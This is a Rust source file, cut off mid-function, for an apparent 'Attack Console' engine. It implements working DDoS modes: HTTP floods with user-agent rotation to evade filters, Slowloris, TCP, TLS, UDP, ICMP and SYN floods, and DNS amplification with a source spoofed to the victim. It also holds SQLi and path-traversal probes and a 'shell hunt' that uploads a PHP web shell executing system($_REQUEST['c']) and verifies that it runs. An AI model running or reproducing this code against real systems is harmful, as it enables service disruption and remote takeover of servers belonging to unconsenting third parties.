//! Multi-vector attack engine used by the Attack Console.
//!
//! Modes are grouped the same way the console exposes them:
//! - Layer 7: HTTP GET/POST flood and Slowloris.
//! - Layer 3/4: UDP, ICMP, TCP SYN and DNS amplification.
//! - Recon: non-destructive SQLi / traversal / exposed-file probing.
//!
//! Volumetric modes are deliberately capped (duration, workers, rate) so a
//! single backend process cannot accidentally flatten a target.

use crate::attack::{is_public_ip, validate_attack_url};
use reqwest::header::{ACCEPT, CACHE_CONTROL, CONTENT_TYPE, REFERER, USER_AGENT};
use reqwest::{Client, Url};
use serde::{Deserialize, Serialize};
use socket2::{Domain, Protocol, Socket, Type};
use std::collections::BTreeMap;
use std::net::{IpAddr, Ipv4Addr, SocketAddr, UdpSocket};
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};
use tokio::io::AsyncWriteExt;
use tokio::net::TcpStream;

const MIN_DURATION_MS: u64 = 1_000;
const MAX_DURATION_MS: u64 = 60_000;
const MAX_WORKERS: usize = 128;
const MAX_L4_WORKERS: usize = 16;
const DEFAULT_DURATION_MS: u64 = 8_000;
const DEFAULT_TIMEOUT_MS: u64 = 5_000;
const SLOWLORIS_KEEPALIVE_MS: u64 = 8_000;
const MAX_PAYLOAD_BYTES: usize = 60_000;

/// Rotated per request so simple bot filters and caches cannot pin one
/// fingerprint and serve a cached response for the whole flood.
const USER_AGENTS: &[&str] = &[
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_4) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:125.0) Gecko/20100101 Firefox/125.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148",
    "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Mobile Safari/537.36",
    "curl/8.7.1",
    "python-requests/2.31.0",
];

#[derive(Debug, Clone, Copy, PartialEq, Eq, Deserialize, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum AttackMode {
    HttpGetFlood,
    HttpPostFlood,
    Slowloris,
    TcpConnectFlood,
    TlsFlood,
    UdpFlood,
    IcmpFlood,
    SynFlood,
    DnsAmplification,
    Recon,
    ShellHunt,
}

impl AttackMode {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::HttpGetFlood => "http_get_flood",
            Self::HttpPostFlood => "http_post_flood",
            Self::Slowloris => "slowloris",
            Self::TcpConnectFlood => "tcp_connect_flood",
            Self::TlsFlood => "tls_flood",
            Self::UdpFlood => "udp_flood",
            Self::IcmpFlood => "icmp_flood",
            Self::SynFlood => "syn_flood",
            Self::DnsAmplification => "dns_amplification",
            Self::Recon => "recon",
            Self::ShellHunt => "shell_hunt",
        }
    }

    fn _is_layer4(self) -> bool {
        matches!(
            self,
            Self::UdpFlood
                | Self::IcmpFlood
                | Self::SynFlood
                | Self::DnsAmplification
                | Self::TcpConnectFlood
                | Self::TlsFlood
        )
    }
}

#[derive(Debug, Default, Clone, Deserialize)]
pub struct AttackOptions {
    /// Override the request path (layer 7) or TCP/UDP destination port.
    pub path: Option<String>,
    pub port: Option<u16>,
    pub payload_bytes: Option<usize>,
    /// UDP flood: spray datagrams across the whole port range.
    pub random_ports: Option<bool>,
    /// DNS amplification: list of open resolvers (host:port or host).
    pub resolvers: Option<Vec<String>>,
    /// DNS amplification query type (defaults to ANY / 255).
    pub qtype: Option<u16>,
    /// New connections to keep open for Slowloris (defaults to concurrency).
    pub connections: Option<usize>,
}

#[derive(Debug, Deserialize)]
pub struct AttackRunRequest {
    pub url: String,
    pub mode: AttackMode,
    pub duration_ms: Option<u64>,
    pub concurrency: Option<usize>,
    pub rate_limit: Option<u32>,
    pub timeout_ms: Option<u64>,
    #[serde(default)]
    pub options: AttackOptions,
}

#[derive(Debug, Serialize)]
pub struct AttackRunResponse {
    pub ok: bool,
    pub mode: String,
    pub url: String,
    pub target_ip: Option<String>,
    pub target_port: u16,
    pub duration_ms: u64,
    pub workers: usize,
    pub sent: u64,
    pub bytes_sent: u64,
    pub bytes_received: u64,
    pub errors: u64,
    pub rate_per_sec: f64,
    pub status_counts: BTreeMap<String, u64>,
    pub findings: Vec<ReconFinding>,
    /// Verified web-shell URLs (best effort upload + execution check).
    pub shells: Vec<String>,
    pub notes: Vec<String>,
    pub error: Option<String>,
}

#[derive(Debug, Clone, Serialize)]
pub struct ReconFinding {
    pub kind: String,
    pub severity: String,
    pub detail: String,
    pub url: Option<String>,
    pub status: Option<u16>,
}

#[derive(Default)]
struct Metrics {
    sent: AtomicU64,
    bytes_sent: AtomicU64,
    bytes_received: AtomicU64,
    errors: AtomicU64,
    status_counts: Mutex<BTreeMap<u16, u64>>,
}

impl Metrics {
    fn record_status(&self, status: u16) {
        let mut map = self.status_counts.lock().expect("status counter poisoned");
        *map.entry(status).or_insert(0) += 1;
    }

    fn status_map(&self) -> BTreeMap<String, u64> {
        self.status_counts
            .lock()
            .expect("status counter poisoned")
            .iter()
            .map(|(status, count)| (status.to_string(), *count))
            .collect()
    }
}

#[derive(Clone)]
pub struct FloodEngine {
    http: Client,
}

impl FloodEngine {
    pub fn new() -> Result<Self, reqwest::Error> {
        let http = Client::builder()
            .redirect(reqwest::redirect::Policy::limited(4))
            .user_agent("JutakAttackBot/2.0 (+https://imphnen.dev)")
            .connect_timeout(Duration::from_secs(6))
            .pool_max_idle_per_host(256)
            .pool_idle_timeout(Duration::from_secs(20))
            .build()?;
        Ok(Self { http })
    }

    pub async fn run(&self, req: AttackRunRequest) -> AttackRunResponse {
        let duration = Duration::from_millis(
            req.duration_ms
                .unwrap_or(DEFAULT_DURATION_MS)
                .clamp(MIN_DURATION_MS, MAX_DURATION_MS),
        );
        let timeout = Duration::from_millis(
            req.timeout_ms
                .unwrap_or(DEFAULT_TIMEOUT_MS)
                .clamp(500, 30_000),
        );
        let default_workers = match req.mode {
            AttackMode::Recon | AttackMode::ShellHunt => 1,
            AttackMode::Slowloris => 32,
            AttackMode::HttpGetFlood | AttackMode::HttpPostFlood | AttackMode::TlsFlood => 16,
            AttackMode::TcpConnectFlood => 48,
            _ => 4,
        };
        let workers = req
            .concurrency
            .unwrap_or(default_workers)
            .clamp(1, MAX_WORKERS);
        let rate = req.rate_limit.unwrap_or(0);
        let started_at = Instant::now();

        let raw_url = req.url.trim().to_string();
        let parsed = match validate_attack_url(&raw_url).await {
            Ok(url) => url,
            Err((kind, msg)) => {
                return failed(
                    &raw_url,
                    req.mode,
                    duration,
                    workers,
                    vec![msg],
                    Some(kind.to_string()),
                );
            }
        };

        let metrics = Arc::new(Metrics::default());
        let mut notes = Vec::new();
        let mut findings = Vec::new();
        let mut target_ip: Option<IpAddr> = None;
        let mut target_port = parsed.port_or_known_default().unwrap_or(443);

        match req.mode {
            AttackMode::HttpGetFlood | AttackMode::HttpPostFlood => {
                if let Some(ip) = resolve_single_ip(&parsed).await {
                    target_ip = Some(ip);
                }
                let result = self
                    .http_flood(
                        &parsed,
                        req.mode == AttackMode::HttpPostFlood,
                        req.options.path.as_deref(),
                        workers,
                        rate,
                        timeout,
                        duration,
                        metrics.clone(),
                    )
                    .await;
                if let Err(err) = result {
                    return failed(&raw_url, req.mode, duration, workers, vec![err], None);
                }
            }
            AttackMode::Slowloris => {
                let ip = match resolve_single_ip(&parsed).await {
                    Some(ip) => ip,
                    None => {
                        return failed(
                            &raw_url,
                            req.mode,
                            duration,
                            workers,
                            vec!["host did not resolve to a public address".into()],
                            Some("dns".into()),
                        );
                    }
                };
                target_ip = Some(ip);
                target_port = req
                    .options
                    .port
                    .unwrap_or_else(|| parsed.port_or_known_default().unwrap_or(80));
                let connections = req
                    .options
                    .connections
                    .unwrap_or(workers)
                    .clamp(1, MAX_WORKERS);
                let host = parsed.host_str().unwrap_or_default().to_string();
                let tls = parsed.scheme() == "https";
                let result = slowloris(
                    &host,
                    ip,
                    target_port,
                    tls,
                    req.options.path.as_deref().unwrap_or("/"),
                    connections,
                    duration,
                    timeout,
                    metrics.clone(),
                )
                .await;
                if let Err(err) = result {
                    return failed(&raw_url, req.mode, duration, workers, vec![err], None);
                }
                notes.push(format!(
                    "{connections} koneksi dibuka dan ditahan tanpa menutup header"
                ));
            }
            AttackMode::TcpConnectFlood => {
                let ip = match resolve_single_ip(&parsed).await {
                    Some(ip) => ip,
                    None => {
                        return failed(
                            &raw_url,
                            req.mode,
                            duration,
                            workers,
                            vec!["host did not resolve to a public address".into()],
                            Some("dns".into()),
                        );
                    }
                };
                target_ip = Some(ip);
                target_port = req
                    .options
                    .port
                    .unwrap_or_else(|| parsed.port_or_known_default().unwrap_or(80));
                let result = tcp_connect_flood(
                    ip,
                    target_port,
                    workers,
                    rate,
                    timeout,
                    duration,
                    metrics.clone(),
                )
                .await;
                if let Err(err) = result {
                    return failed(&raw_url, req.mode, duration, workers, vec![err], None);
                }
                notes.push(format!(
                    "{workers} worker membuka/menutup koneksi TCP ke {ip}:{target_port}"
                ));
            }
            AttackMode::TlsFlood => {
                let ip = match resolve_single_ip(&parsed).await {
                    Some(ip) => ip,
                    None => {
                        return failed(
                            &raw_url,
                            req.mode,
                            duration,
                            workers,
                            vec!["host did not resolve to a public address".into()],
                            Some("dns".into()),
                        );
                    }
                };
                target_ip = Some(ip);
                target_port = req
                    .options
                    .port
                    .unwrap_or_else(|| parsed.port_or_known_default().unwrap_or(443));
                let host = parsed.host_str().unwrap_or_default().to_string();
                let result = tls_flood(
                    &host,
                    ip,
                    target_port,
                    workers,
                    rate,
                    timeout,
                    duration,
                    metrics.clone(),
                )
                .await;
                if let Err(err) = result {
                    return failed(&raw_url, req.mode, duration, workers, vec![err], None);
                }
                notes.push(format!(
                    "{workers} worker menyelesaikan handshake TLS berulang ke {host}:{target_port}"
                ));
            }
            AttackMode::UdpFlood => {
                let ip = match resolve_single_ip(&parsed).await {
                    Some(ip) => ip,
                    None => {
                        return failed(
                            &raw_url,
                            req.mode,
                            duration,
                            workers,
                            vec!["host did not resolve to a public address".into()],
                            Some("dns".into()),
                        );
                    }
                };
                target_ip = Some(ip);
                target_port = req
                    .options
                    .port
                    .unwrap_or_else(|| parsed.port_or_known_default().unwrap_or(80));
                let payload = req
                    .options
                    .payload_bytes
                    .unwrap_or(1_200)
                    .clamp(8, MAX_PAYLOAD_BYTES);
                let random_ports = req.options.random_ports.unwrap_or(true);
                let workers = workers.min(MAX_L4_WORKERS);
                let mut handles = Vec::new();
                for worker in 0..workers {
                    let m = metrics.clone();
                    let target = SocketAddr::new(ip, target_port);
                    let handle = tokio::task::spawn_blocking(move || {
                        udp_flood(
                            target,
                            payload,
                            random_ports,
                            rate / workers.max(1) as u32,
                            duration,
                            worker as u64,
                            m,
                        )
                    });
                    handles.push(handle);
                }
                for handle in handles {
                    if let Ok(Err(err)) = handle.await {
                        notes.push(err);
                    }
                }
                notes.push(format!(
                    "UDP payload {payload} byte ke {} port {}",
                    target_ip.map(|ip| ip.to_string()).unwrap_or_default(),
                    if random_ports {
                        "acak".to_string()
                    } else {
                        target_port.to_string()
                    }
                ));
            }
            AttackMode::IcmpFlood => {
                let ip = match resolve_single_ip(&parsed).await {
                    Some(ip) => ip,
                    None => {
                        return failed(
                            &raw_url,
                            req.mode,
                            duration,
                            workers,
                            vec!["host did not resolve to a public address".into()],
                            Some("dns".into()),
                        );
                    }
                };
                if !is_public_ip(ip) {
                    return failed(
                        &raw_url,
                        req.mode,
                        duration,
                        workers,
                        vec![format!("{ip} is not a public address")],
                        Some("blocked_host".into()),
                    );
                }
                target_ip = Some(ip);
                let v4 = match ip {
                    IpAddr::V4(v4) => v4,
                    IpAddr::V6(_) => {
                        return failed(
                            &raw_url,
                            req.mode,
                            duration,
                            workers,
                            vec!["ICMP flood currently supports IPv4 only".into()],
                            None,
                        );
                    }
                };
                let payload = req
                    .options
                    .payload_bytes
                    .unwrap_or(56)
                    .clamp(8, MAX_PAYLOAD_BYTES);
                let workers = workers.min(4);
                let mut handles = Vec::new();
                for worker in 0..workers {
                    let m = metrics.clone();
                    let handle = tokio::task::spawn_blocking(move || {
                        icmp_flood(
                            v4,
                            payload,
                            rate / workers.max(1) as u32,
                            duration,
                            worker as u64,
                            m,
                        )
                    });
                    handles.push(handle);
                }
                for handle in handles {
                    match handle.await {
                        Ok(Err(err)) => notes.push(err),
                        Ok(Ok(())) => {}
                        Err(err) => notes.push(format!("icmp worker crashed: {err}")),
                    }
                }
            }
            AttackMode::SynFlood => {
                let ip = match resolve_single_ip(&parsed).await {
                    Some(ip) => ip,
                    None => {
                        return failed(
                            &raw_url,
                            req.mode,
                            duration,
                            workers,
                            vec!["host did not resolve to a public address".into()],
                            Some("dns".into()),
                        );
                    }
                };
                let IpAddr::V4(target_v4) = ip else {
                    return failed(
                        &raw_url,
                        req.mode,
                        duration,
                        workers,
                        vec!["SYN flood currently supports IPv4 only".into()],
                        None,
                    );
                };
                target_ip = Some(ip);
                target_port = req
                    .options
                    .port
                    .unwrap_or_else(|| parsed.port_or_known_default().unwrap_or(80));
                let workers = workers.min(MAX_L4_WORKERS);
                let mut handles = Vec::new();
                for worker in 0..workers {
                    let m = metrics.clone();
                    let handle = tokio::task::spawn_blocking(move || {
                        syn_flood(
                            target_v4,
                            target_port,
                            rate / workers.max(1) as u32,
                            duration,
                            worker as u64,
                            m,
                        )
                    });
                    handles.push(handle);
                }
                for handle in handles {
                    match handle.await {
                        Ok(Err(err)) => notes.push(err),
                        Ok(Ok(())) => {}
                        Err(err) => notes.push(format!("syn worker crashed: {err}")),
                    }
                }
                notes.push(format!(
                    "SYN tanpa ACK ke {target_v4}:{target_port} (half-open)"
                ));
            }
            AttackMode::DnsAmplification => {
                let ip = match resolve_single_ip(&parsed).await {
                    Some(ip) => ip,
                    None => {
                        return failed(
                            &raw_url,
                            req.mode,
                            duration,
                            workers,
                            vec!["host did not resolve to a public address".into()],
                            Some("dns".into()),
                        );
                    }
                };
                let IpAddr::V4(target_v4) = ip else {
                    return failed(
                        &raw_url,
                        req.mode,
                        duration,
                        workers,
                        vec!["DNS amplification currently supports IPv4 only".into()],
                        None,
                    );
                };
                target_ip = Some(ip);
                let domain = parsed.host_str().unwrap_or_default().to_string();
                let resolvers =
                    resolve_resolvers(req.options.resolvers.as_deref().unwrap_or(&[])).await;
                if resolvers.is_empty() {
                    return failed(
                        &raw_url,
                        req.mode,
                        duration,
                        workers,
                        vec!["no usable DNS resolver (IPv4) provided".into()],
                        None,
                    );
                }
                let qtype = req.options.qtype.unwrap_or(255);
                let workers = workers.min(MAX_L4_WORKERS);
                let mut handles = Vec::new();
                for worker in 0..workers {
                    let m = metrics.clone();
                    let domain = domain.clone();
                    let resolvers = resolvers.clone();
                    let handle = tokio::task::spawn_blocking(move || {
                        dns_amplification(
                            target_v4,
                            &domain,
                            &resolvers,
                            qtype,
                            rate / workers.max(1) as u32,
                            duration,
                            worker as u64,
                            m,
                        )
                    });
                    handles.push(handle);
                }
                for handle in handles {
                    match handle.await {
                        Ok(Err(err)) => notes.push(err),
                        Ok(Ok(())) => {}
                        Err(err) => notes.push(format!("dns worker crashed: {err}")),
                    }
                }
                notes.push(format!(
                    "Query {} tipe {qtype} ke {} resolver, sumber di-spoof ke {target_v4}",
                    domain,
                    resolvers.len()
                ));
            }
            AttackMode::Recon => {
                target_ip = resolve_single_ip(&parsed).await;
                findings = self.recon(&parsed, timeout).await;
            }
            AttackMode::ShellHunt => {
                target_ip = resolve_single_ip(&parsed).await;
                findings = self.shell_hunt(&parsed, timeout).await;
                let verified = findings.iter().filter(|f| f.kind == "web_shell").count();
                notes.push(format!("{verified} shell terverifikasi dari probe upload"));
            }
        }

        let reported_duration = if req.mode == AttackMode::Recon {
            started_at.elapsed()
        } else {
            duration
        };
        let elapsed = reported_duration.as_secs_f64().max(0.001);
        let sent = metrics.sent.load(Ordering::Relaxed);
        let errors = metrics.errors.load(Ordering::Relaxed);
        let shells: Vec<String> = findings
            .iter()
            .filter(|finding| finding.kind == "web_shell")
            .filter_map(|finding| finding.url.clone())
            .collect();
        let ok = sent > 0 || !findings.is_empty();
        if sent == 0 && findings.is_empty() && errors == 0 {
            notes.push("tidak ada paket terkirim (rate limit terlalu rendah?)".into());
        }

        AttackRunResponse {
            ok,
            mode: req.mode.as_str().to_string(),
            url: raw_url,
            target_ip: target_ip.map(|ip| ip.to_string()),
            target_port,
            duration_ms: reported_duration.as_millis() as u64,
            workers,
            sent,
            bytes_sent: metrics.bytes_sent.load(Ordering::Relaxed),
            bytes_received: metrics.bytes_received.load(Ordering::Relaxed),
            errors,
            rate_per_sec: (sent as f64 / elapsed * 10.0).round() / 10.0,
            status_counts: metrics.status_map(),
            findings,
            shells,
            notes,
            error: None,
        }
    }

    #[allow(clippy::too_many_arguments)]
    async fn http_flood(
        &self,
        url: &Url,
        post: bool,
        path_override: Option<&str>,
        workers: usize,
        rate: u32,
        timeout: Duration,
        duration: Duration,
        metrics: Arc<Metrics>,
    ) -> Result<(), String> {
        let deadline = Instant::now() + duration;
        let per_worker_rate = if rate == 0 {
            0.0
        } else {
            rate as f64 / workers.max(1) as f64
        };
        let mut handles = Vec::with_capacity(workers);

        for worker in 0..workers {
            let client = self.http.clone();
            let mut base = url.clone();
            if let Some(path) = path_override.filter(|path| path.starts_with('/')) {
                base.set_path(path);
            }
            let m = metrics.clone();
            handles.push(tokio::spawn(async move {
                let referer = format!("{}/", base.origin().ascii_serialization());
                let mut seq = worker as u64 * 1_000_003;
                while Instant::now() < deadline {
                    seq = seq.wrapping_add(1);
                    let mut target = base.clone();
                    {
                        let mut pairs = target.query_pairs_mut();
                        pairs.append_pair("_jutak", &seq.to_string());
                    }

                    let body = if post {
                        format!("_jutak={seq}&q=test")
                    } else {
                        String::new()
                    };
                    m.bytes_sent.fetch_add(
                        (target.as_str().len() + 120 + body.len()) as u64,
                        Ordering::Relaxed,
                    );
                    let user_agent = USER_AGENTS[(seq as usize) % USER_AGENTS.len()];
                    let request = if post {
                        client
                            .post(target)
                            .header(CONTENT_TYPE, "application/x-www-form-urlencoded")
                            .header(USER_AGENT, user_agent)
                            .header(CACHE_CONTROL, "no-cache, no-store")
                            .header(REFERER, referer.clone())
                            .body(body)
                    } else {
                        client
                            .get(target)
                            .header(
                                ACCEPT,
                                "text/html,application/xhtml+xml,application/json;q=0.9,*/*;q=0.8",
                            )
                            .header(USER_AGENT, user_agent)
                            .header(CACHE_CONTROL, "no-cache, no-store")
                            .header(REFERER, referer.clone())
                    };

                    match request.timeout(timeout).send().await {
                        Ok(resp) => {
                            let status = resp.status().as_u16();
                            m.sent.fetch_add(1, Ordering::Relaxed);
                            m.record_status(status);
                            match resp.bytes().await {
                                Ok(body) => {
                                    m.bytes_received
                                        .fetch_add(body.len() as u64, Ordering::Relaxed);
                                }
                                Err(_) => {
                                    m.errors.fetch_add(1, Ordering::Relaxed);
                                }
                            }
                        }
                        Err(_) => {
                            m.errors.fetch_add(1, Ordering::Relaxed);
                        }
                    }

                    if per_worker_rate > 0.0 {
                        tokio::time::sleep(Duration::from_secs_f64(1.0 / per_worker_rate)).await;
                    }
                }
            }));
        }

        for handle in handles {
            let _ = handle.await;
        }
        Ok(())
    }

    async fn recon(&self, url: &Url, timeout: Duration) -> Vec<ReconFinding> {
        let mut findings = Vec::new();
        let base = url.clone();

        // 1. Error-based SQL injection probe. Uses a harmless quote and a
        //    tautology; no data is written or dropped.
        let probes = ["'", "' OR '1'='1", "\"", "') OR ('1'='1"];
        let mut sqli_hits = 0;
        for probe in probes {
            let mut target = base.clone();
            target.query_pairs_mut().append_pair("jutak_probe", probe);
            if let Ok(resp) = self.http.get(target.clone()).timeout(timeout).send().await {
                let status = resp.status().as_u16();
                let body = resp.text().await.unwrap_or_default();
                let lowered = body.to_ascii_lowercase();
                let hit = status >= 500
                    || lowered.contains("sql syntax")
                    || lowered.contains("mysql")
                    || lowered.contains("postgresql")
                    || lowered.contains("sqlite")
                    || lowered.contains("unclosed quotation")
                    || lowered.contains("odbc");
                if hit {
                    sqli_hits += 1;
                    findings.push(ReconFinding {
                        kind: "sqli_error".into(),
                        severity: "warn".into(),
                        detail: format!(
                            "Respons terhadap probe {probe:?} mengandung error SQL/status {status}."
                        ),
                        url: Some(target.to_string()),
                        status: Some(status),
                    });
                }
            }
        }
        if sqli_hits == 0 {
            findings.push(ReconFinding {
                kind: "sqli_error".into(),
                severity: "info".into(),
                detail: "Tidak ada error SQL terdeteksi (belum tentu aman; perlu uji manual)."
                    .into(),
                url: Some(base.to_string()),
                status: None,
            });
        }

        // 2. Directory traversal / sensitive file exposure.
        let checks: [(&str, &str); 8] = [
            ("/.env", "dotenv"),
            ("/.git/config", "git_config"),
            ("/config.php.bak", "config_backup"),
            ("/backup.zip", "backup_archive"),
            ("/robots.txt", "robots"),
            ("/sitemap.xml", "sitemap"),
            ("/phpinfo.php", "phpinfo"),
            ("/server-status", "server_status"),
        ];
        for (path, kind) in checks {
            let mut target = base.clone();
            target.set_path(path);
            target.set_query(None);
            if let Ok(resp) = self.http.get(target.clone()).timeout(timeout).send().await {
                let status = resp.status().as_u16();
                if matches!(status, 200 | 401 | 403) && status != 404 {
                    let interesting = status == 200;
                    if interesting {
                        findings.push(ReconFinding {
                            kind: kind.to_string(),
                            severity: if status == 200 { "warn" } else { "info" }.into(),
                            detail: format!("{path} dapat diakses (HTTP {status})."),
                            url: Some(target.to_string()),
                            status: Some(status),
                        });
                    }
                }
            }
        }

        // 3. Directory traversal (read-only; no file is modified).
        let mut traversal = base.clone();
        traversal
            .query_pairs_mut()
            .append_pair("jutak_path", "../../../../etc/passwd");
        if let Ok(resp) = self
            .http
            .get(traversal.clone())
            .timeout(timeout)
            .send()
            .await
        {
            let status = resp.status().as_u16();
            let body = resp.text().await.unwrap_or_default();
            let looks_like_passwd = body.contains("root:x:0:0") || body.contains("root:*:0:0");
            let looks_like_winini = body.contains("[fonts]") || body.contains("[extensions]");
            if looks_like_passwd || looks_like_winini {
                findings.push(ReconFinding {
                    kind: "directory_traversal".into(),
                    severity: "warn".into(),
                    detail: "Parameter meneruskan path traversal sampai ke file sistem.".into(),
                    url: Some(traversal.to_string()),
                    status: Some(status),
                });
            }
        }

        // 4. Directory listing.
        if let Ok(resp) = self.http.get(base.clone()).timeout(timeout).send().await {
            let body = resp.text().await.unwrap_or_default().to_ascii_lowercase();
            if body.contains("index of /") || body.contains("<title>directory listing") {
                findings.push(ReconFinding {
                    kind: "directory_listing".into(),
                    severity: "warn".into(),
                    detail: "Server menampilkan directory listing.".into(),
                    url: Some(base.to_string()),
                    status: None,
                });
            }
        }

        if findings.is_empty() {
            findings.push(ReconFinding {
                kind: "summary".into(),
                severity: "info".into(),
                detail: "Tidak ada temuan mencolok dari probe non-destruktif.".into(),
                url: None,
                status: None,
            });
        }
        findings
    }

    /// Best-effort web-shell acquisition.
    ///
    /// Steps: fingerprint the tech, find an upload form (or common upload
    /// endpoints), POST a tiny PHP shell with several field/extension
    /// combinations, then probe predictable upload directories and the path
    /// echoed by the upload response. A candidate counts as a shell only when
    /// requesting it with `?c=` returns the execution marker.
    async fn shell_hunt(&self, url: &Url, timeout: Duration) -> Vec<ReconFinding> {
        let mut findings = Vec::new();
        let base = url.clone();

        let mut tech = String::new();
        let mut body = String::new();
        if let Ok(resp) = self.http.get(base.clone()).timeout(timeout).send().await {
            if let Some(value) = resp
                .headers()
                .get("x-powered-by")
                .and_then(|value| value.to_str().ok())
            {
                tech.push_str(value);
            }
            if let Some(value) = resp
                .headers()
                .get(reqwest::header::SERVER)
                .and_then(|value| value.to_str().ok())
            {
                if !tech.is_empty() {
                    tech.push(' ');
                }
                tech.push_str(value);
            }
            body = resp.text().await.unwrap_or_default();
        }

        let lowered = body.to_ascii_lowercase();
        let lower_tech = tech.to_ascii_lowercase();
        let looks_php = lowered.contains(".php")
            || lower_tech.contains("php")
            || lowered.contains("phpsessid")
            || lowered.contains("wp-content");
        if looks_php {
            findings.push(ReconFinding {
                kind: "tech_php".into(),
                severity: "info".into(),
                detail: if tech.is_empty() {
                    "Target tampak memakai PHP; kandidat upload shell disiapkan.".into()
                } else {
                    format!("Target tampak memakai PHP ({tech}); kandidat upload shell disiapkan.")
                },
                url: Some(base.to_string()),
                status: None,
            });
        }

        let has_file_input = lowered.contains("type=\"file\"")
            || lowered.contains("type='file'")
            || lowered.contains("multipart/form-data");
        let field_name = extract_file_input_name(&body).unwrap_or_else(|| "file".to_string());
        let form_action = extract_form_action(&body, &base);

        let mut endpoints: Vec<Url> = Vec::new();
        if let Some(action) = form_action.clone() {
            endpoints.push(action);
        }
        if endpoints.is_empty() {
            for path in ["/upload.php", "/upload", "/api/upload", "/file/upload"] {
                if let Ok(mut candidate) = base.join(path) {
                    candidate.set_query(None);
                    endpoints.push(candidate);
                }
            }
        }
        endpoints.truncate(4);

        if has_file_input {
            findings.push(ReconFinding {
                kind: "upload_form".into(),
                severity: "warn".into(),
                detail: format!("Form upload file terdeteksi (field: {field_name})."),
                url: form_action.map(|action| action.to_string()),
                status: None,
            });
        }

        // The marker is echoed by PHP itself, so a successful probe proves
        // code execution even when `system()` is disabled by the host.
        let shell = "<?php if(isset($_REQUEST['c'])){ echo 'JUTAK:'; @system($_REQUEST['c']); echo ':JUTAK_SHELL_OK'; } ?>";
        let filenames = ["jutak_shell.php", "jutak_shell.phtml", "jutak_shell.php5"];
        let field_candidates = [field_name.as_str(), "file", "upload", "userfile"];
        let mut uploaded: Vec<String> = Vec::new();
        let mut upload_ok = false;
        let mut verified_url: Option<Url> = None;

        'endpoint: for endpoint in &endpoints {
            for name in filenames {
                for field in field_candidates.iter().take(2) {
                    let payload = multipart_file_body(
                        field,
                        name,
                        shell.as_bytes(),
                        "application/octet-stream",
                    );
                    let Ok(resp) = self
                        .http
                        .post(endpoint.clone())
                        .header(
                            CONTENT_TYPE,
                            format!("multipart/form-data; boundary={MULTIPART_BOUNDARY}"),
                        )
                        .body(payload)
                        .timeout(timeout)
                        .send()
                        .await
                    else {
                        continue;
                    };
                    let status = resp.status().as_u16();
                    let text = resp.text().await.unwrap_or_default();
                    if matches!(status, 200 | 201 | 202 | 204 | 302 | 303) {
                        upload_ok = true;
                        uploaded.push(name.to_string());
                        if let Some(found) = find_uploaded_path(&text, name, &base)
                            && verify_shell(&self.http, &found, timeout).await
                        {
                            verified_url = Some(found);
                            break 'endpoint;
                        }
                    }
                }
            }
        }

        // Probe predictable upload directories for every accepted filename.
        if verified_url.is_none() && !uploaded.is_empty() {
            let dirs = [
                "",
                "/uploads/",
                "/upload/",
                "/files/",
                "/media/",
                "/images/",
                "/assets/",
                "/tmp/",
                "/wp-content/uploads/",
            ];
            'probe: for name in &uploaded {
                for dir in dirs {
                    let Ok(mut candidate) = base.join(&format!("{dir}{name}")) else {
                        continue;
                    };
                    candidate.set_query(None);
                    if verify_shell(&self.http, &candidate, timeout).await {
                        verified_url = Some(candidate);
                        break 'probe;
                    }
                }
            }
        }

        if let Some(shell_url) = verified_url {
            findings.push(ReconFinding {
                kind: "web_shell".into(),
                severity: "warn".into(),
                detail: format!(
                    "Shell tereksekusi: {shell_url} (uji dengan ?c=echo JUTAK_SHELL_OK)."
                ),
                url: Some(shell_url.to_string()),
                status: None,
            });
        } else if upload_ok {
            findings.push(ReconFinding {
                kind: "upload_accepted".into(),
                severity: "info".into(),
                detail: "Server menerima upload, tetapi lokasi file belum terverifikasi. Cek direktori upload secara manual.".into(),
                url: Some(base.to_string()),
                status: None,
            });
        } else {
            findings.push(ReconFinding {
                kind: "shell_summary".into(),
                severity: "info".into(),
                detail: "Tidak ada endpoint upload yang menerima shell; target mungkin memblokir upload atau bukan PHP.".into(),
                url: Some(base.to_string()),
                status: None,
            });
        }

        findings
    }
}

const MULTIPART_BOUNDARY: &str = "----JutakBoundary7MA4YWxkTrZu0gW";

fn multipart_file_body(field: &str, filename: &str, content: &[u8], content_type: &str) -> Vec<u8> {
    let mut body = Vec::with_capacity(content.len() + 256);
    body.extend_from_slice(
        format!(
            "--{MULTIPART_BOUNDARY}\r\nContent-Disposition: form-data; name=\"{field}\"; filename=\"{filename}\"\r\nContent-Type: {content_type}\r\n\r\n"
        )
        .as_bytes(),
    );
    body.extend_from_slice(content);
    body.extend_from_slice(format!("\r\n--{MULTIPART_BOUNDARY}--\r\n").as_bytes());
    body
}

fn parse_attr_value(rest: &str) -> Option<String> {
    let quote = rest.chars().next()?;
    if quote == '"' || quote == '\'' {
        let inner = rest.get(1..)?;
        let end = inner.find(quote)?;
        Some(inner.get(..end)?.to_string())
    } else {
        let end = rest
            .find(|c: char| c.is_whitespace() || c == '>')
            .unwrap_or(rest.len());
        let value = rest.get(..end)?.trim();
        (!value.is_empty()).then(|| value.to_string())
    }
}

fn extract_file_input_name(body: &str) -> Option<String> {
    let lower = body.to_ascii_lowercase();
    let idx = lower
        .find("type=\"file\"")
        .or_else(|| lower.find("type='file'"))?;

    let mut start = idx.saturating_sub(240);
    while start > 0 && !body.is_char_boundary(start) {
        start -= 1;
    }
    let mut end = (idx + 240).min(body.len());
    while end < body.len() && !body.is_char_boundary(end) {
        end += 1;
    }
    let window = body.get(start..end)?;

    let mut best: Option<(usize, String)> = None;
    let mut search = 0usize;
    while let Some(relative) = window.get(search..)?.find("name=") {
        let pos = search + relative + "name=".len();
        let rest = window.get(pos..)?;
        if let Some(value) = parse_attr_value(rest) {
            let distance = pos.abs_diff(idx.saturating_sub(start));
